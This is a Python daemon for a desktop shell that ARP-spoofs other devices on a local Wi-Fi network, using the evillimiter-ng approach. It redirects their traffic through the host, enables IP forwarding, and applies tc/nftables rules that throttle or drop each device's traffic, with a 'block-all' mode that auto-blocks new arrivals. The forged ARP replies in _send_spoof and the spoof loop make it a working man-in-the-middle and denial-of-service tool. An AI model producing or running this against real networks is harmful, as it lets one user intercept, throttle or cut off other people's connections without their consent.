#!/usr/bin/env python3
"""Headless ARP-spoof + nftables + tc HTB bandwidth limiter daemon for Ronan Shell.

Integrates evillimiter-ng's Scapy ARP spoofing approach with Linux nftables (fwmark / drop)
and tc HTB + fq_codel per-device rate limiting on a Wi-Fi client interface (home LAN).

Only root runs this daemon (launched once per session via pkexec).
The invoking desktop user communicates over a UID/GID-restricted Unix domain socket.
"""

import argparse
import ipaddress
import json
import os
import re
import signal
import socket
import subprocess
import sys
import threading
import time

RUN_DIR = "/run/ronan-shell-limiter"
SOCK_PATH = os.path.join(RUN_DIR, "daemon.sock")
STATE_PATH = os.path.join(RUN_DIR, "state.json")
PID_PATH = os.path.join(RUN_DIR, "daemon.pid")
NFT_TABLE = "ronan_limiter"
BROADCAST_MAC = "ff:ff:ff:ff:ff:ff"
IFACE_RE = re.compile(r"^[a-zA-Z0-9._-]+$")
MAC_RE = re.compile(r"^([0-9a-f]{2}:){5}[0-9a-f]{2}$")

# Lazy-loaded Scapy symbols so non-root syntax checks / imports stay fast
_ARP = None
_Ether = None
_sendp = None
_srp = None


def _ensure_scapy():
    global _ARP, _Ether, _sendp, _srp
    if _ARP is None:
        from scapy.layers.l2 import ARP, Ether, sendp, srp

        _ARP = ARP
        _Ether = Ether
        _sendp = sendp
        _srp = srp


def _run(cmd, check=False, timeout=5):
    return subprocess.run(
        cmd,
        capture_output=True,
        text=True,
        check=check,
        timeout=timeout,
    )


def _validate_iface(iface):
    if not IFACE_RE.match(iface or ""):
        raise ValueError(f"Invalid interface name: {iface!r}")
    if iface in ("lo", "ifb0"):
        raise ValueError(f"Refusing to run on interface: {iface}")
    if not os.path.isdir(f"/sys/class/net/{iface}"):
        raise ValueError(f"Interface not found: {iface}")
    return iface


def _validate_ipv4(ip):
    addr = ipaddress.IPv4Address(str(ip).strip())
    if addr.is_loopback or addr.is_multicast or addr.is_unspecified:
        raise ValueError(f"Disallowed IPv4 address: {ip}")
    return str(addr)


def _validate_mac(mac):
    m = str(mac or "").strip().lower()
    if not MAC_RE.match(m):
        return ""
    if m == BROADCAST_MAC or m == "00:00:00:00:00:00":
        return ""
    return m


def _read_ip_forward():
    try:
        with open("/proc/sys/net/ipv4/ip_forward", "r", encoding="utf-8") as fh:
            return fh.read().strip()
    except OSError:
        return "0"


def _set_ip_forward(val):
    _run(["sysctl", "-w", f"net.ipv4.ip_forward={val}"])


def _get_iface_mac(iface):
    try:
        with open(f"/sys/class/net/{iface}/address", "r", encoding="utf-8") as fh:
            return _validate_mac(fh.read())
    except OSError:
        return ""


def _resolve_mac_from_neigh(iface, ip):
    try:
        res = _run(["ip", "-j", "neigh", "show", ip, "dev", iface], timeout=3)
        if res.returncode == 0 and res.stdout.strip():
            items = json.loads(res.stdout)
            for item in items:
                mac = _validate_mac(item.get("lladdr", ""))
                if mac:
                    return mac
    except (OSError, subprocess.SubprocessError, ValueError):
        pass
    return ""


def _resolve_mac_arp(iface, ip):
    mac = _resolve_mac_from_neigh(iface, ip)
    if mac:
        return mac
    try:
        _ensure_scapy()
        pkt = _Ether(dst=BROADCAST_MAC) / _ARP(pdst=ip)
        ans, _ = _srp(pkt, iface=iface, timeout=1.5, retry=1, verbose=0)
        for _, rcv in ans:
            mac = _validate_mac(rcv[_Ether].src)
            if mac:
                return mac
    except Exception:
        pass
    return ""


def _get_default_gateway(iface):
    try:
        res = _run(["ip", "-j", "route", "show", "default", "dev", iface], timeout=3)
        if res.returncode == 0 and res.stdout.strip():
            for route in json.loads(res.stdout):
                gw = route.get("gateway")
                if gw:
                    return _validate_ipv4(gw)
    except (OSError, subprocess.SubprocessError, ValueError):
        pass
    return ""


def _get_iface_ipv4(iface):
    try:
        res = _run(["ip", "-j", "-4", "addr", "show", "dev", iface], timeout=3)
        if res.returncode == 0 and res.stdout.strip():
            for entry in json.loads(res.stdout):
                for info in entry.get("addr_info", []):
                    if info.get("family") == "inet" and info.get("local"):
                        return _validate_ipv4(info["local"])
    except (OSError, subprocess.SubprocessError, ValueError):
        pass
    return ""


def _detect_global_ipv6(iface):
    try:
        res = _run(["ip", "-j", "-6", "addr", "show", "dev", iface], timeout=3)
        if res.returncode == 0 and res.stdout.strip():
            for entry in json.loads(res.stdout):
                for info in entry.get("addr_info", []):
                    if info.get("family") == "inet6" and info.get("scope") == "global":
                        return True
    except (OSError, subprocess.SubprocessError, ValueError):
        pass
    return False


def _iface_is_up(iface):
    try:
        with open(f"/sys/class/net/{iface}/operstate", "r", encoding="utf-8") as fh:
            state = fh.read().strip().lower()
            return state in ("up", "unknown")
    except OSError:
        return False


def _list_ipv4_neighbors(iface):
    """Return list of (ip, mac, states) for usable IPv4 neighbor entries."""
    entries = []
    try:
        res = _run(["ip", "-j", "neigh", "show", "dev", iface], timeout=3)
        if res.returncode != 0 or not res.stdout.strip():
            return entries
        for item in json.loads(res.stdout):
            dst = str(item.get("dst", "")).strip()
            if not dst or ":" in dst:
                continue
            try:
                ip = _validate_ipv4(dst)
            except ValueError:
                continue
            mac = _validate_mac(item.get("lladdr", ""))
            states = item.get("state") or []
            if isinstance(states, str):
                states = [states]
            if not mac or all(s in ("FAILED", "INCOMPLETE") for s in states):
                continue
            entries.append((ip, mac, states))
    except (OSError, subprocess.SubprocessError, ValueError):
        pass
    return entries


class ArpLimiterDaemon:
    def __init__(self, iface, gateway_ip, self_ip, uid, gid):
        self.iface = _validate_iface(iface)
        self.self_ip = _validate_ipv4(self_ip or _get_iface_ipv4(self.iface))
        self.gateway_ip = _validate_ipv4(gateway_ip or _get_default_gateway(self.iface))
        self.self_mac = _get_iface_mac(self.iface)
        self.gateway_mac = _resolve_mac_arp(self.iface, self.gateway_ip)
        if not self.gateway_mac:
            raise RuntimeError(f"Gagal mendapatkan MAC address router/gateway ({self.gateway_ip})")

        self.uid = int(uid)
        self.gid = int(gid)
        self.orig_ip_forward = _read_ip_forward()
        self.spoof_interval = 1.0
        self.ipv6_global = _detect_global_ipv6(self.iface)

        self._lock = threading.Lock()
        self._running = True
        self._lock_network = False
        self._lock_expires_at = None
        self._next_id = 10
        self._next_event_id = 1
        self._events = []
        self._prev_bytes = {}
        self._host_rates = {}
        # ip -> {
        #   "mac": str, "mode": "limit"|"block",
        #   "down_mbps": float, "up_mbps": float,
        #   "down_kbps": int, "up_kbps": int,
        #   "down_id": int|None, "up_id": int|None,
        #   "expires_at": float|None,
        # }
        self._hosts = {}
        self._spoof_thread = None
        self._last_reconcile = 0.0
        self._last_net_check = 0.0

    def _alloc_id(self):
        # caller holds self._lock
        used = set()
        for info in self._hosts.values():
            if info.get("down_id"):
                used.add(info["down_id"])
            if info.get("up_id"):
                used.add(info["up_id"])
        while self._next_id in used or self._next_id >= 990:
            self._next_id = 10 if self._next_id >= 990 else self._next_id + 1
        cid = self._next_id
        self._next_id += 1
        return cid

    # ---------- Kernel setup / teardown ----------

    def setup_network(self):
        _ensure_scapy()
        if self.orig_ip_forward != "1":
            _set_ip_forward(1)

        # Clean any stale state from a crashed previous run
        self._teardown_rules()

        # Root HTB qdisc; default 999 keeps our own PC traffic at full speed
        _run(["tc", "qdisc", "add", "dev", self.iface, "root", "handle", "1:", "htb", "default", "999"], check=True)
        _run(["tc", "class", "add", "dev", self.iface, "parent", "1:", "classid", "1:999", "htb", "rate", "1000mbit", "ceil", "1000mbit"], check=True)
        _run(["tc", "qdisc", "add", "dev", self.iface, "parent", "1:999", "handle", "999:", "fq_codel"], check=True)

        # Dedicated nftables table for marks and drops
        _run(["nft", "add", "table", "ip", NFT_TABLE], check=True)
        _run(["nft", "add", "chain", "ip", NFT_TABLE, "forward", "{ type filter hook forward priority filter; policy accept; }"], check=True)
        _run(["nft", "add", "chain", "ip", NFT_TABLE, "postrouting", "{ type filter hook postrouting priority mangle; policy accept; }"], check=True)

    def _teardown_rules(self):
        _run(["nft", "delete", "table", "ip", NFT_TABLE])
        _run(["tc", "qdisc", "del", "dev", self.iface, "root"])
        _run(["tc", "qdisc", "del", "dev", self.iface, "ingress"])
        _run(["tc", "qdisc", "del", "dev", "ifb0", "root"])

    # ---------- Per-host nft / tc ----------

    def _delete_nft_rules_for_ip(self, ip):
        res = _run(["nft", "-j", "-a", "list", "table", "ip", NFT_TABLE], timeout=4)
        if res.returncode != 0 or not res.stdout.strip():
            return
        try:
            items = json.loads(res.stdout).get("nftables", [])
        except ValueError:
            return
        for entry in items:
            rule = entry.get("rule")
            if not rule:
                continue
            chain = rule.get("chain")
            handle = rule.get("handle")
            if chain not in ("forward", "postrouting") or handle is None:
                continue
            matched = False
            for expr in rule.get("expr", []):
                m = expr.get("match")
                if not m:
                    continue
                left = m.get("left", {}).get("payload", {})
                if left.get("field") in ("saddr", "daddr") and m.get("right") == ip:
                    matched = True
                    break
            if matched:
                _run(["nft", "delete", "rule", "ip", NFT_TABLE, chain, "handle", str(handle)])

    def _delete_tc_id(self, cid):
        if not cid:
            return
        _run(["tc", "filter", "del", "dev", self.iface, "parent", "1:", "prio", str(cid)])
        _run(["tc", "class", "del", "dev", self.iface, "parent", "1:", "classid", f"1:{cid}"])

    def _clear_host_rules_locked(self, ip):
        info = self._hosts.get(ip)
        if not info:
            return
        self._delete_nft_rules_for_ip(ip)
        self._delete_tc_id(info.get("down_id"))
        self._delete_tc_id(info.get("up_id"))

    def _apply_tc_class(self, cid, kbps, direction_field, ip):
        rate_str = f"{max(8, int(kbps))}kbit"
        _run(["tc", "class", "add", "dev", self.iface, "parent", "1:", "classid", f"1:{cid}", "htb", "rate", rate_str, "ceil", rate_str], check=True)
        _run(["tc", "qdisc", "add", "dev", self.iface, "parent", f"1:{cid}", "handle", f"{cid}:", "fq_codel"], check=True)
        _run(["tc", "filter", "add", "dev", self.iface, "parent", "1:", "protocol", "ip", "prio", str(cid), "handle", str(cid), "fw", "flowid", f"1:{cid}"], check=True)
        _run(["nft", "add", "rule", "ip", NFT_TABLE, "postrouting", "ip", direction_field, ip, "counter", "meta", "mark", "set", hex(cid)], check=True)

    # ---------- ARP Spoofing & Restoration ----------

    def _send_spoof(self, ip, mac):
        pkts = [
            _Ether(dst=self.gateway_mac) / _ARP(op=2, psrc=ip, pdst=self.gateway_ip, hwdst=self.gateway_mac),
            _Ether(dst=mac) / _ARP(op=2, psrc=self.gateway_ip, pdst=ip, hwdst=mac),
        ]
        for p in pkts:
            _sendp(p, iface=self.iface, verbose=0)

    def _send_restore(self, ip, mac):
        pkts = [
            _Ether(dst=BROADCAST_MAC) / _ARP(op=2, psrc=ip, hwsrc=mac, pdst=self.gateway_ip, hwdst=BROADCAST_MAC),
            _Ether(dst=BROADCAST_MAC) / _ARP(op=2, psrc=self.gateway_ip, hwsrc=self.gateway_mac, pdst=ip, hwdst=BROADCAST_MAC),
        ]
        for p in pkts:
            _sendp(p, iface=self.iface, verbose=0, count=3)

    def _sample_nft_rates_locked(self):
        """Read nftables byte counters per IP and update rx_kbps (down) / tx_kbps (up)."""
        if not self._hosts:
            self._prev_bytes.clear()
            self._host_rates.clear()
            return
        res = _run(["nft", "-j", "list", "table", "ip", NFT_TABLE], timeout=3)
        if res.returncode != 0 or not res.stdout.strip():
            return
        try:
            items = json.loads(res.stdout).get("nftables", [])
        except ValueError:
            return

        totals = {}  # ip -> [down_bytes, up_bytes]
        for entry in items:
            rule = entry.get("rule")
            if not rule:
                continue
            chain = rule.get("chain")
            if chain not in ("forward", "postrouting"):
                continue
            ip = ""
            direction = ""
            nbytes = None
            for expr in rule.get("expr", []):
                m = expr.get("match")
                if m:
                    left = m.get("left", {}).get("payload", {})
                    field = left.get("field")
                    if field in ("saddr", "daddr") and isinstance(m.get("right"), str):
                        ip = m["right"]
                        direction = field
                c = expr.get("counter")
                if isinstance(c, dict) and isinstance(c.get("bytes"), (int, float)):
                    nbytes = int(c["bytes"])
            if not ip or ip not in self._hosts or nbytes is None:
                continue
            pair = totals.setdefault(ip, [0, 0])
            if direction == "daddr":
                pair[0] += nbytes
            elif direction == "saddr":
                pair[1] += nbytes

        now = time.monotonic()
        for ip in list(self._hosts.keys()):
            down_b, up_b = totals.get(ip, [0, 0])
            prev = self._prev_bytes.get(ip)
            rx_kbps = 0.0
            tx_kbps = 0.0
            if prev is not None:
                dt = now - prev[0]
                if 0.2 <= dt <= 30.0:
                    dd = max(0, down_b - prev[1])
                    du = max(0, up_b - prev[2])
                    rx_kbps = round((dd * 8.0) / (dt * 1000.0), 1)
                    tx_kbps = round((du * 8.0) / (dt * 1000.0), 1)
            self._prev_bytes[ip] = (now, down_b, up_b)
            self._host_rates[ip] = {"rx_kbps": rx_kbps, "tx_kbps": tx_kbps}

        for ip in list(self._prev_bytes.keys()):
            if ip not in self._hosts:
                self._prev_bytes.pop(ip, None)
                self._host_rates.pop(ip, None)

    def _append_event_locked(self, ip, mac, mode, reason):
        ev_id = self._next_event_id
        self._next_event_id += 1
        self._events.append({
            "id": ev_id,
            "ip": ip,
            "mac": mac,
            "mode": mode,
            "reason": reason,
            "ts": time.time(),
        })
        if len(self._events) > 20:
            self._events = self._events[-20:]

    def _add_block_rule_locked(self, ip, mac, expires_at):
        self._clear_host_rules_locked(ip)
        _run(["nft", "add", "rule", "ip", NFT_TABLE, "forward", "ip", "saddr", ip, "counter", "drop"], check=True)
        _run(["nft", "add", "rule", "ip", NFT_TABLE, "forward", "ip", "daddr", ip, "counter", "drop"], check=True)
        self._hosts[ip] = {
            "mac": mac,
            "mode": "block",
            "down_mbps": 0.0,
            "up_mbps": 0.0,
            "down_kbps": 0,
            "up_kbps": 0,
            "down_id": None,
            "up_id": None,
            "expires_at": expires_at,
        }

    def _reconcile_neighbors_locked(self):
        """Migrate rules if a tracked MAC changed IP, and auto-block new devices when Lock Network is ON."""
        if not self._hosts and not self._lock_network:
            return False

        neighs = _list_ipv4_neighbors(self.iface)
        if not neighs:
            return False

        # Prefer active/reachable states if a MAC appears under more than one IP
        state_rank = {"REACHABLE": 4, "DELAY": 3, "PROBE": 2, "STALE": 1}
        best_ip_for_mac = {}
        for ip, mac, states in neighs:
            if ip == self.self_ip or ip == self.gateway_ip:
                continue
            score = max((state_rank.get(s, 0) for s in states), default=0)
            prev = best_ip_for_mac.get(mac)
            if prev is None or score > prev[1]:
                best_ip_for_mac[mac] = (ip, score)

        changed = False

        # 1. MAC-based migration if a tracked device changed IP (DHCP renewal / static IP)
        for old_ip, info in list(self._hosts.items()):
            mac = info.get("mac", "")
            if not mac or mac not in best_ip_for_mac:
                continue
            new_ip, score = best_ip_for_mac[mac]
            if new_ip == old_ip or score < 1:
                continue
            if new_ip in self._hosts:
                continue
            try:
                self._clear_host_rules_locked(old_ip)
                self._hosts.pop(old_ip, None)
                self._prev_bytes.pop(old_ip, None)
                self._host_rates.pop(old_ip, None)

                if info["mode"] == "block":
                    self._add_block_rule_locked(new_ip, mac, info.get("expires_at"))
                else:
                    down_id = self._alloc_id() if info.get("down_kbps", 0) > 0 else None
                    up_id = self._alloc_id() if info.get("up_kbps", 0) > 0 else None
                    if down_id is not None:
                        self._apply_tc_class(down_id, info["down_kbps"], "daddr", new_ip)
                    if up_id is not None:
                        self._apply_tc_class(up_id, info["up_kbps"], "saddr", new_ip)
                    self._hosts[new_ip] = dict(info, down_id=down_id, up_id=up_id)
                self._send_spoof(new_ip, mac)
                self._append_event_locked(new_ip, mac, info["mode"], "migrated")
                changed = True
            except Exception:
                self._delete_nft_rules_for_ip(new_ip)

        # 2. Auto-block newly joined devices while Network Lock (Block All) is active
        if self._lock_network:
            now = time.time()
            if self._lock_expires_at is not None and now >= self._lock_expires_at:
                self._lock_network = False
                self._lock_expires_at = None
                changed = True
            else:
                for ip, mac, _states in neighs:
                    if ip == self.self_ip or ip == self.gateway_ip or ip in self._hosts:
                        continue
                    try:
                        self._add_block_rule_locked(ip, mac, self._lock_expires_at)
                        self._send_spoof(ip, mac)
                        self._append_event_locked(ip, mac, "block", "auto_blocked")
                        changed = True
                    except Exception:
                        self._delete_nft_rules_for_ip(ip)

        return changed

    def _network_still_valid(self):
        if not _iface_is_up(self.iface):
            return False
        cur_ip = _get_iface_ipv4(self.iface)
        cur_gw = _get_default_gateway(self.iface)
        if not cur_ip or cur_ip != self.self_ip:
            return False
        if cur_gw and cur_gw != self.gateway_ip:
            return False
        return True

    def _spoof_loop(self):
        while self._running:
            mono = time.monotonic()
            if mono - self._last_net_check >= 4.0:
                self._last_net_check = mono
                if not self._network_still_valid():
                    self._running = False
                    return
                self.ipv6_global = _detect_global_ipv6(self.iface)

            now = time.time()
            expired = []
            with self._lock:
                targets = []
                for ip, info in self._hosts.items():
                    exp = info.get("expires_at")
                    if exp is not None and now >= exp:
                        expired.append(ip)
                    else:
                        targets.append((ip, info["mac"]))
            for ip in expired:
                try:
                    self._free_host(ip, reason="expired")
                except Exception:
                    pass
            for ip, mac in targets:
                if not self._running:
                    return
                try:
                    self._send_spoof(ip, mac)
                except Exception:
                    pass

            with self._lock:
                dirty = False
                if mono - self._last_reconcile >= 4.0:
                    self._last_reconcile = mono
                    try:
                        dirty = self._reconcile_neighbors_locked()
                    except Exception:
                        pass
                if self._hosts or dirty:
                    try:
                        self._sample_nft_rates_locked()
                        self._write_state_locked()
                    except Exception:
                        pass
                interval = 1.0 if 0 < len(self._hosts) <= 12 else 2.0

            time.sleep(interval)

    def start_spoofer(self):
        self._spoof_thread = threading.Thread(target=self._spoof_loop, daemon=True)
        self._spoof_thread.start()

    # ---------- State persistence ----------

    def _build_status_locked(self):
        now = time.time()
        client_limits = {}
        for ip, info in self._hosts.items():
            exp = info.get("expires_at")
            rem = max(0, int(round(exp - now))) if exp is not None else 0
            rates = self._host_rates.get(ip, {})
            client_limits[ip] = {
                "mac": info["mac"],
                "mode": info["mode"],
                "blocked": info["mode"] == "block",
                "down_mbps": info["down_mbps"],
                "up_mbps": info["up_mbps"],
                "expires_at": exp,
                "remaining_sec": rem,
                "rx_kbps": float(rates.get("rx_kbps", 0.0) or 0.0),
                "tx_kbps": float(rates.get("tx_kbps", 0.0) or 0.0),
            }
        return {
            "active": True,
            "engine": "evillimiter-arp",
            "iface": self.iface,
            "self_ip": self.self_ip,
            "gateway": self.gateway_ip,
            "gateway_mac": self.gateway_mac,
            "ipv6_global": bool(self.ipv6_global),
            "lock_network": bool(self._lock_network),
            "count": len(client_limits),
            "client_limits": client_limits,
            "events": list(self._events[-10:]),
        }

    def _write_state_locked(self):
        st = self._build_status_locked()
        tmp = STATE_PATH + ".tmp"
        try:
            with open(tmp, "w", encoding="utf-8") as fh:
                json.dump(st, fh, separators=(",", ":"))
            os.chmod(tmp, 0o644)
            os.replace(tmp, STATE_PATH)
        except OSError:
            pass
        return st

    # ---------- Command handlers ----------

    def _check_target_ip(self, ip):
        ip = _validate_ipv4(ip)
        if ip == self.self_ip:
            raise ValueError("Tidak dapat membatasi PC ini melalui ARP spoofing (gunakan card 'This PC').")
        if ip == self.gateway_ip:
            raise ValueError("Tidak dapat menargetkan router/gateway.")
        return ip

    def handle_command(self, req):
        cmd = str(req.get("cmd", "")).strip()
        if cmd == "status":
            with self._lock:
                st = self._build_status_locked()
            st["ok"] = True
            return st

        if cmd == "limit":
            ip = self._check_target_ip(req.get("ip", ""))
            down_mbps = round(max(0.0, float(req.get("down_mbps", 0) or 0)), 2)
            up_mbps = round(max(0.0, float(req.get("up_mbps", 0) or 0)), 2)
            duration_min = max(0.0, float(req.get("duration_min", 0) or 0))
            expires_at = (time.time() + duration_min * 60.0) if duration_min > 0 else None
            down_kbps = int(round(down_mbps * 1000))
            up_kbps = int(round(up_mbps * 1000))
            if down_kbps <= 0 and up_kbps <= 0:
                return self._free_host(ip)

            mac = _validate_mac(req.get("mac", "")) or _resolve_mac_arp(self.iface, ip)
            if not mac:
                raise RuntimeError(f"Tidak dapat menemukan MAC address untuk {ip}")

            with self._lock:
                self._clear_host_rules_locked(ip)
                down_id = self._alloc_id() if down_kbps > 0 else None
                up_id = self._alloc_id() if up_kbps > 0 else None
                try:
                    if down_id is not None:
                        self._apply_tc_class(down_id, down_kbps, "daddr", ip)
                    if up_id is not None:
                        self._apply_tc_class(up_id, up_kbps, "saddr", ip)
                except Exception:
                    self._delete_nft_rules_for_ip(ip)
                    self._delete_tc_id(down_id)
                    self._delete_tc_id(up_id)
                    self._hosts.pop(ip, None)
                    self._write_state_locked()
                    raise

                self._hosts[ip] = {
                    "mac": mac,
                    "mode": "limit",
                    "down_mbps": down_mbps,
                    "up_mbps": up_mbps,
                    "down_kbps": down_kbps,
                    "up_kbps": up_kbps,
                    "down_id": down_id,
                    "up_id": up_id,
                    "expires_at": expires_at,
                }
                self._send_spoof(ip, mac)
                st = self._write_state_locked()
            st["ok"] = True
            return st

        if cmd == "block":
            ip = self._check_target_ip(req.get("ip", ""))
            duration_min = max(0.0, float(req.get("duration_min", 0) or 0))
            expires_at = (time.time() + duration_min * 60.0) if duration_min > 0 else None
            mac = _validate_mac(req.get("mac", "")) or _resolve_mac_arp(self.iface, ip)
            if not mac:
                raise RuntimeError(f"Tidak dapat menemukan MAC address untuk {ip}")

            with self._lock:
                self._clear_host_rules_locked(ip)
                try:
                    _run(["nft", "add", "rule", "ip", NFT_TABLE, "forward", "ip", "saddr", ip, "counter", "drop"], check=True)
                    _run(["nft", "add", "rule", "ip", NFT_TABLE, "forward", "ip", "daddr", ip, "counter", "drop"], check=True)
                except Exception:
                    self._delete_nft_rules_for_ip(ip)
                    self._hosts.pop(ip, None)
                    self._write_state_locked()
                    raise

                self._hosts[ip] = {
                    "mac": mac,
                    "mode": "block",
                    "down_mbps": 0.0,
                    "up_mbps": 0.0,
                    "down_kbps": 0,
                    "up_kbps": 0,
                    "down_id": None,
                    "up_id": None,
                    "expires_at": expires_at,
                }
                self._send_spoof(ip, mac)
                st = self._write_state_locked()
            st["ok"] = True
            return st

        if cmd == "block-all":
            targets = req.get("targets") or []
            duration_min = max(0.0, float(req.get("duration_min", 0) or 0))
            expires_at = (time.time() + duration_min * 60.0) if duration_min > 0 else None
            blocked_ips = []
            with self._lock:
                for t in targets:
                    if not isinstance(t, dict):
                        continue
                    try:
                        ip = self._check_target_ip(t.get("ip", ""))
                    except ValueError:
                        continue
                    mac = _validate_mac(t.get("mac", "")) or _resolve_mac_arp(self.iface, ip)
                    if not mac:
                        continue
                    try:
                        self._add_block_rule_locked(ip, mac, expires_at)
                    except Exception:
                        self._delete_nft_rules_for_ip(ip)
                        continue
                    try:
                        self._send_spoof(ip, mac)
                    except Exception:
                        pass
                    blocked_ips.append(ip)
                self._lock_network = True
                self._lock_expires_at = expires_at
                st = self._write_state_locked()
            st["ok"] = True
            st["blocked_ips"] = blocked_ips
            return st

        if cmd == "free-all":
            with self._lock:
                self._lock_network = False
                self._lock_expires_at = None
                targets = [(ip, info["mac"]) for ip, info in self._hosts.items()]
                for ip, _ in targets:
                    self._clear_host_rules_locked(ip)
                self._hosts.clear()
                self._prev_bytes.clear()
                self._host_rates.clear()
                st = self._write_state_locked()
            for ip, mac in targets:
                try:
                    self._send_restore(ip, mac)
                except Exception:
                    pass
            st["ok"] = True
            return st

        if cmd == "free":
            ip = _validate_ipv4(req.get("ip", ""))
            return self._free_host(ip)

        if cmd == "stop":
            self._running = False
            return {"ok": True, "active": False, "count": 0, "client_limits": {}}

        raise ValueError(f"Unknown command: {cmd!r}")

    def _free_host(self, ip, reason="manual"):
        with self._lock:
            if reason == "manual":
                self._lock_network = False
                self._lock_expires_at = None
            info = self._hosts.get(ip)
            self._clear_host_rules_locked(ip)
            self._hosts.pop(ip, None)
            self._prev_bytes.pop(ip, None)
            self._host_rates.pop(ip, None)
            if info and reason == "expired":
                self._append_event_locked(ip, info.get("mac", ""), info.get("mode", "limit"), "expired")
            st = self._write_state_locked()
        if info:
            try:
                self._send_restore(ip, info["mac"])
            except Exception:
                pass
        st["ok"] = True
        return st

    # ---------- Server loop & cleanup ----------

    def serve(self):
        os.makedirs(RUN_DIR, mode=0o755, exist_ok=True)
        try:
            os.unlink(SOCK_PATH)
        except FileNotFoundError:
            pass

        self.setup_network()
        with self._lock:
            self._write_state_locked()

        with open(PID_PATH, "w", encoding="utf-8") as fh:
            fh.write(str(os.getpid()))
        os.chmod(PID_PATH, 0o644)

        srv = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        srv.bind(SOCK_PATH)
        os.chown(SOCK_PATH, 0, self.gid)
        os.chmod(SOCK_PATH, 0o660)
        srv.listen(8)
        srv.settimeout(0.5)

        self.start_spoofer()

        def _on_signal(_sig, _frame):
            self._running = False

        signal.signal(signal.SIGTERM, _on_signal)
        signal.signal(signal.SIGINT, _on_signal)

        try:
            while self._running:
                try:
                    conn, _ = srv.accept()
                except socket.timeout:
                    continue
                except OSError:
                    break
                with conn:
                    try:
                        conn.settimeout(5.0)
                        raw = b""
                        while len(raw) < 65536:
                            chunk = conn.recv(4096)
                            if not chunk:
                                break
                            raw += chunk
                            if b"\n" in raw:
                                break
                        line = raw.split(b"\n", 1)[0].decode("utf-8", errors="replace").strip()
                        req = json.loads(line) if line else {}
                        resp = self.handle_command(req)
                    except Exception as exc:
                        resp = {"ok": False, "error": str(exc)}
                    try:
                        conn.sendall((json.dumps(resp, separators=(",", ":")) + "\n").encode("utf-8"))
                    except OSError:
                        pass
        finally:
            srv.close()
            self.cleanup()

    def cleanup(self):
        self._running = False
        with self._lock:
            targets = [(ip, info["mac"]) for ip, info in self._hosts.items()]
            self._hosts.clear()

        for ip, mac in targets:
            try:
                self._send_restore(ip, mac)
            except Exception:
                pass

        try:
            self._teardown_rules()
        except Exception:
            pass

        if self.orig_ip_forward != "1":
            try:
                _set_ip_forward(self.orig_ip_forward)
            except Exception:
                pass

        for path in (SOCK_PATH, STATE_PATH, PID_PATH):
            try:
                os.unlink(path)
            except FileNotFoundError:
                pass
            except OSError:
                pass


def _wait_for_socket(timeout=4.0):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if os.path.exists(SOCK_PATH):
            try:
                with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as s:
                    s.settimeout(0.5)
                    s.connect(SOCK_PATH)
                    s.sendall(b'{"cmd":"status"}\n')
                    data = s.recv(4096)
                    if data:
                        return True
            except OSError:
                pass
        time.sleep(0.1)
    return False


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("action", choices=["start", "serve"])
    parser.add_argument("--iface", required=True)
    parser.add_argument("--gateway", default="")
    parser.add_argument("--self-ip", default="")
    parser.add_argument("--uid", type=int, default=0)
    parser.add_argument("--gid", type=int, default=0)
    args = parser.parse_args()

    if os.geteuid() != 0:
        print("arp_limiter_daemon must run as root.", file=sys.stderr)
        sys.exit(1)

    if args.action == "start":
        if _wait_for_socket(timeout=0.3):
            sys.exit(0)
        os.makedirs(RUN_DIR, mode=0o755, exist_ok=True)
        cmd = [
            sys.executable,
            os.path.abspath(__file__),
            "serve",
            "--iface", args.iface,
            "--gateway", args.gateway,
            "--self-ip", args.self_ip,
            "--uid", str(args.uid),
            "--gid", str(args.gid),
        ]
        log_path = os.path.join(RUN_DIR, "daemon.log")
        launched_via_systemd = False
        try:
            res = subprocess.run(
                [
                    "systemd-run",
                    "--quiet",
                    "--collect",
                    "--unit=ronan-arp-limiter-live",
                    f"--property=StandardOutput=append:{log_path}",
                    f"--property=StandardError=append:{log_path}",
                ] + cmd,
                capture_output=True,
                text=True,
                timeout=5,
            )
            launched_via_systemd = (res.returncode == 0)
        except (OSError, subprocess.SubprocessError):
            launched_via_systemd = False

        if not launched_via_systemd:
            with open(log_path, "ab") as log_fh:
                subprocess.Popen(
                    cmd,
                    stdin=subprocess.DEVNULL,
                    stdout=log_fh,
                    stderr=log_fh,
                    start_new_session=True,
                    close_fds=True,
                )
        if _wait_for_socket(timeout=5.0):
            sys.exit(0)
        print("ARP limiter daemon gagal start. Cek /run/ronan-shell-limiter/daemon.log", file=sys.stderr)
        sys.exit(1)

    daemon = ArpLimiterDaemon(
        iface=args.iface,
        gateway_ip=args.gateway,
        self_ip=args.self_ip,
        uid=args.uid,
        gid=args.gid,
    )
    daemon.serve()


if __name__ == "__main__":
    main()
